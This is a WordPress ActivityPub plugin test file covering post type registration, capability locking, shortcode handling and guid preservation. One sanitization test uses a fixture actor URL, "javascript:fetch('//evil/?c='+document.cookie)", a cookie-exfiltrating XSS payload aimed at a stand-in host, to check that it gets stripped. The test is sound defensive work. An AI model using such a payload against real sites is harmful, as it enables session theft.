<?php
/**
 * Test file for Post Types.
 *
 * @package Activitypub
 */

namespace Activitypub\Tests;

use Activitypub\Collection\Remote_Actors;
use Activitypub\Post_Types;

/**
 * Test class for Post Types.
 *
 * @coversDefaultClass \Activitypub\Post_Types
 */
class Test_Post_Types extends \WP_UnitTestCase {

	/**
	 * Set up test environment.
	 */
	public function set_up(): void {
		parent::set_up();
		Post_Types::init();
	}

	/**
	 * Test prevent_empty_post_meta method.
	 *
	 * @covers ::prevent_empty_post_meta
	 */
	public function test_prevent_empty_post_meta() {
		$post_id = self::factory()->post->create( array( 'post_author' => 1 ) );

		// Storing the default value should be prevented.
		\update_post_meta( $post_id, 'activitypub_max_image_attachments', ACTIVITYPUB_MAX_IMAGE_ATTACHMENTS );
		$this->assertFalse( \metadata_exists( 'post', $post_id, 'activitypub_max_image_attachments' ) );

		// Storing a non-default value should work.
		\update_post_meta( $post_id, 'activitypub_max_image_attachments', ACTIVITYPUB_MAX_IMAGE_ATTACHMENTS + 3 );
		$this->assertTrue( \metadata_exists( 'post', $post_id, 'activitypub_max_image_attachments' ) );
		$this->assertEquals( ACTIVITYPUB_MAX_IMAGE_ATTACHMENTS + 3, \get_post_meta( $post_id, 'activitypub_max_image_attachments', true ) );

		\delete_post_meta( $post_id, 'activitypub_max_image_attachments' );
	}

	/**
	 * Test that the ap_tombstone post type is registered and non-public.
	 *
	 * @covers ::register_tombstone_post_type
	 */
	public function test_ap_tombstone_post_type_registered() {
		$this->assertTrue( \post_type_exists( 'ap_tombstone' ) );

		$post_type = \get_post_type_object( 'ap_tombstone' );
		$this->assertFalse( $post_type->public );
		$this->assertFalse( $post_type->publicly_queryable );
		$this->assertFalse( $post_type->show_ui );
		$this->assertFalse( $post_type->show_in_rest );
		$this->assertFalse( $post_type->delete_with_user );
		$this->assertTrue( $post_type->exclude_from_search );
	}

	/**
	 * A remote actor's URL and icon are attacker-controlled and stored verbatim,
	 * so the actor_info REST field must strip script-executing schemes before the
	 * admin UI renders them as links.
	 *
	 * @covers ::register_ap_actor_rest_field
	 */
	public function test_actor_info_rest_field_sanitizes_dangerous_urls() {
		Post_Types::register_ap_actor_rest_field();

		$post_id = Remote_Actors::create(
			array(
				'id'                => 'https://remote.example.com/actor/mallory',
				'type'              => 'Person',
				'url'               => "javascript:fetch('//evil/?c='+document.cookie)",
				'icon'              => array(
					'type' => 'Image',
					'url'  => 'javascript:alert(document.domain)',
				),
				'inbox'             => 'https://remote.example.com/actor/mallory/inbox',
				'name'              => 'Mallory',
				'preferredUsername' => 'mallory',
			)
		);
		$this->assertIsInt( $post_id );

		$info = $this->get_actor_info( $post_id );

		$this->assertSame( '', $info['url'], 'A javascript: actor URL should be stripped.' );
		$this->assertSame( '', $info['icon'], 'A javascript: icon URL should be stripped.' );
	}

	/**
	 * Legitimate http(s) actor URLs must pass through the actor_info REST field untouched.
	 *
	 * @covers ::register_ap_actor_rest_field
	 */
	public function test_actor_info_rest_field_preserves_safe_urls() {
		Post_Types::register_ap_actor_rest_field();

		$post_id = Remote_Actors::create(
			array(
				'id'                => 'https://remote.example.com/actor/alice',
				'type'              => 'Person',
				'url'               => 'https://remote.example.com/@alice',
				'icon'              => array(
					'type' => 'Image',
					'url'  => 'https://remote.example.com/avatar.png',
				),
				'inbox'             => 'https://remote.example.com/actor/alice/inbox',
				'name'              => 'Alice',
				'preferredUsername' => 'alice',
			)
		);
		$this->assertIsInt( $post_id );

		$info = $this->get_actor_info( $post_id );

		$this->assertSame( 'https://remote.example.com/@alice', $info['url'] );
		$this->assertSame( 'https://remote.example.com/avatar.png', $info['icon'] );
	}

	/**
	 * Invoke the registered actor_info REST field callback for a given actor post.
	 *
	 * @param int $post_id Remote actor post ID.
	 * @return array The actor_info payload.
	 */
	private function get_actor_info( $post_id ) {
		global $wp_rest_additional_fields;

		$callback = $wp_rest_additional_fields[ Remote_Actors::POST_TYPE ]['actor_info']['get_callback'];

		return \call_user_func( $callback, array( 'id' => $post_id ) );
	}

	/**
	 * Only who the plugin means to may edit or delete a post the plugin stores.
	 *
	 * Loops over every post type the plugin registers, so a new one fails until it is decided.
	 * The post belongs to another user.
	 *
	 * @covers ::register_remote_actors_post_type
	 * @covers ::register_inbox_post_type
	 * @covers ::register_outbox_post_type
	 * @covers ::register_post_post_type
	 * @covers ::register_extra_fields_post_types
	 * @covers ::register_oauth_post_types
	 * @covers ::register_tombstone_post_type
	 */
	public function test_internal_post_types_are_locked() {
		// Editor edits, Editor deletes, Administrator edits, Administrator deletes.
		$nobody   = array( false, false, false, false );
		$expected = array(
			// Only the plugin writes them.
			'ap_inbox'           => $nobody,
			'ap_outbox'          => $nobody,
			'ap_oauth_client'    => $nobody,
			'ap_tombstone'       => $nobody,
			'ap_post'            => $nobody,
			// It sets capabilities without `map_meta_cap`, so core asks for a capability no role has.
			'ap_actor'           => $nobody,
			// Users manage their own profile fields, an administrator may remove the one of another user.
			'ap_extrafield'      => array( false, false, false, true ),
			// Administrators manage the profile fields of the blog.
			'ap_extrafield_blog' => array( false, false, true, true ),
		);

		$owner         = self::factory()->user->create( array( 'role' => 'author' ) );
		$editor        = self::factory()->user->create( array( 'role' => 'editor' ) );
		$administrator = self::factory()->user->create( array( 'role' => 'administrator' ) );

		$checked = 0;
		foreach ( \get_post_types( array(), 'names' ) as $post_type ) {
			if ( 0 !== \strpos( $post_type, 'ap_' ) ) {
				continue;
			}

			$this->assertArrayHasKey( $post_type, $expected, \sprintf( 'Decide who may edit and delete %s.', $post_type ) );

			$post_id = \wp_insert_post(
				array(
					'post_type'   => $post_type,
					'post_status' => 'publish',
					'post_title'  => 'internal',
					'post_author' => $owner,
				)
			);

			\wp_set_current_user( $editor );
			$this->assertSame( $expected[ $post_type ][0], \current_user_can( 'edit_post', $post_id ), \sprintf( 'Editor edits %s.', $post_type ) );
			$this->assertSame( $expected[ $post_type ][1], \current_user_can( 'delete_post', $post_id ), \sprintf( 'Editor deletes %s.', $post_type ) );

			\wp_set_current_user( $administrator );
			$this->assertSame( $expected[ $post_type ][2], \current_user_can( 'edit_post', $post_id ), \sprintf( 'Administrator edits %s.', $post_type ) );
			$this->assertSame( $expected[ $post_type ][3], \current_user_can( 'delete_post', $post_id ), \sprintf( 'Administrator deletes %s.', $post_type ) );

			// A post type only the plugin writes has the locked capabilities, so nobody creates or publishes its posts either.
			if ( $nobody === $expected[ $post_type ] && 'ap_actor' !== $post_type ) {
				$capabilities = \array_intersect_key( (array) \get_post_type_object( $post_type )->cap, Post_Types::LOCKED_CAPABILITIES );

				$this->assertEquals( Post_Types::LOCKED_CAPABILITIES, $capabilities, \sprintf( '%s has the locked capabilities.', $post_type ) );
				$this->assertFalse( \current_user_can( 'publish_post', $post_id ), \sprintf( 'Administrator publishes %s.', $post_type ) );
			}

			++$checked;
		}

		$this->assertSame( \count( $expected ), $checked, 'Every post type of the plugin is checked.' );

		// A user still edits and deletes their own profile field.
		$own_field = \wp_insert_post(
			array(
				'post_type'   => 'ap_extrafield',
				'post_status' => 'publish',
				'post_title'  => 'own',
				'post_author' => $owner,
			)
		);
		\wp_set_current_user( $owner );
		$this->assertTrue( \current_user_can( 'edit_post', $own_field ) );
		$this->assertTrue( \current_user_can( 'delete_post', $own_field ) );

		// Only an administrator creates and publishes a profile field of the blog.
		\wp_set_current_user( $editor );
		$this->assertFalse( \current_user_can( \get_post_type_object( 'ap_extrafield_blog' )->cap->create_posts ) );
		$this->assertFalse( \current_user_can( \get_post_type_object( 'ap_extrafield_blog' )->cap->publish_posts ) );
	}

	/**
	 * Only the plugin creates, renames, assigns and deletes the terms of its taxonomies.
	 *
	 * Loops over every taxonomy the plugin registers, so a new one fails until it is decided.
	 *
	 * @covers ::register_post_post_type
	 */
	public function test_internal_taxonomies_are_locked() {
		\wp_set_current_user( self::factory()->user->create( array( 'role' => 'administrator' ) ) );

		$checked = 0;
		foreach ( \get_taxonomies( array(), 'objects' ) as $taxonomy ) {
			if ( 0 !== \strpos( $taxonomy->name, 'ap_' ) ) {
				continue;
			}

			$term = \wp_insert_term( 'internal', $taxonomy->name );

			$this->assertFalse( \current_user_can( $taxonomy->cap->manage_terms ), $taxonomy->name );
			$this->assertFalse( \current_user_can( $taxonomy->cap->assign_terms ), $taxonomy->name );
			$this->assertFalse( \current_user_can( 'edit_term', $term['term_id'] ), $taxonomy->name );
			$this->assertFalse( \current_user_can( 'delete_term', $term['term_id'] ), $taxonomy->name );
			++$checked;
		}

		$this->assertSame( 2, $checked, 'The tags and the object types of cached posts are locked.' );
	}

	/**
	 * A post from another server stored before its content was encoded runs no shortcodes.
	 *
	 * @covers ::skip_remote_post_shortcodes
	 */
	public function test_remote_post_content_runs_no_shortcode() {
		\add_shortcode( 'activitypub_test_tag', '__return_empty_string' );
		\wp_embed_register_handler(
			'activitypub_test',
			'#https://embed\.example/.*#i',
			static function () {
				return 'activitypub-test-embed';
			}
		);

		$content = '<p>[activitypub_test_tag]</p><p>[embed]https://embed.example/video[/embed]</p>';
		$remote  = self::factory()->post->create_and_get(
			array(
				'post_type'    => 'ap_post',
				'post_content' => $content,
			)
		);
		$local   = self::factory()->post->create_and_get( array( 'post_content' => $content ) );

		// phpcs:ignore WordPress.WP.GlobalVariablesOverride.Prohibited
		$GLOBALS['post'] = $remote;
		$remote_content  = \apply_filters( 'the_content', $remote->post_content );
		// phpcs:ignore WordPress.WP.GlobalVariablesOverride.Prohibited
		$GLOBALS['post'] = $local;
		$local_content   = \apply_filters( 'the_content', $local->post_content );

		unset( $GLOBALS['post'] );
		\wp_embed_unregister_handler( 'activitypub_test' );
		\remove_shortcode( 'activitypub_test_tag' );

		$this->assertStringContainsString( '[activitypub_test_tag]', $remote_content, 'The shortcode stays as text.' );
		$this->assertStringContainsString( '[embed]https://embed.example/video[/embed]', $remote_content, 'The embed stays as text.' );
		$this->assertStringNotContainsString( 'activitypub_test_tag', $local_content, 'Local posts still run shortcodes.' );
		$this->assertStringContainsString( 'activitypub-test-embed', $local_content, 'Local posts still run embeds.' );
	}

	/**
	 * An update keeps the stored `guid` of a post whose `guid` is an ActivityPub ID.
	 *
	 * Loops over every post type the plugin registers, so a new one fails until it is decided:
	 * its `guid` is an ID that lookups match, or it is listed here with the reason.
	 *
	 * @covers ::keep_guid
	 */
	public function test_update_keeps_the_guid_of_an_id() {
		$not_an_id = array(
			// The guid is the permalink of a profile field.
			'ap_extrafield',
			'ap_extrafield_blog',
			// The guid is the permalink of the client.
			'ap_oauth_client',
			// Looked up by the hash in post_name, the guid is only informational.
			'ap_tombstone',
		);

		$id      = "https://example.com/uri-test/o'brien?a=1&b=2";
		$checked = 0;

		foreach ( \get_post_types( array(), 'names' ) as $post_type ) {
			if ( 0 !== \strpos( $post_type, 'ap_' ) || \in_array( $post_type, $not_an_id, true ) ) {
				continue;
			}

			// The form of an insert, and the raw ID as a row written directly keeps it.
			$inserted = self::factory()->post->create(
				array(
					'post_type' => $post_type,
					'guid'      => \esc_url_raw( $id ),
				)
			);
			$raw      = self::factory()->post->create( array( 'post_type' => $post_type ) );
			$GLOBALS['wpdb']->update( $GLOBALS['wpdb']->posts, array( 'guid' => $id ), array( 'ID' => $raw ) );
			\clean_post_cache( $raw );

			foreach ( array( $inserted, $raw ) as $post_id ) {
				$stored = \get_post_field( 'guid', $post_id, 'raw' );

				\wp_update_post(
					array(
						'ID'         => $post_id,
						'post_title' => 'Updated',
					)
				);
				$this->assertSame( $stored, \get_post_field( 'guid', $post_id, 'raw' ), $post_type );

				// In wp-admin, core also runs these two filters on the guid it writes back.
				\add_filter( 'post_guid', 'wp_strip_all_tags' );
				\add_filter( 'post_guid', 'wp_kses_data' );
				\wp_update_post(
					array(
						'ID'         => $post_id,
						'post_title' => 'Updated in wp-admin',
					)
				);
				\remove_filter( 'post_guid', 'wp_strip_all_tags' );
				\remove_filter( 'post_guid', 'wp_kses_data' );

				$this->assertSame( $stored, \get_post_field( 'guid', $post_id, 'raw' ), $post_type . ' in wp-admin' );
			}
			++$checked;
		}

		$this->assertSame( 4, $checked, 'Remote actors, remote posts, Inbox and Outbox keep their guid.' );
	}
}
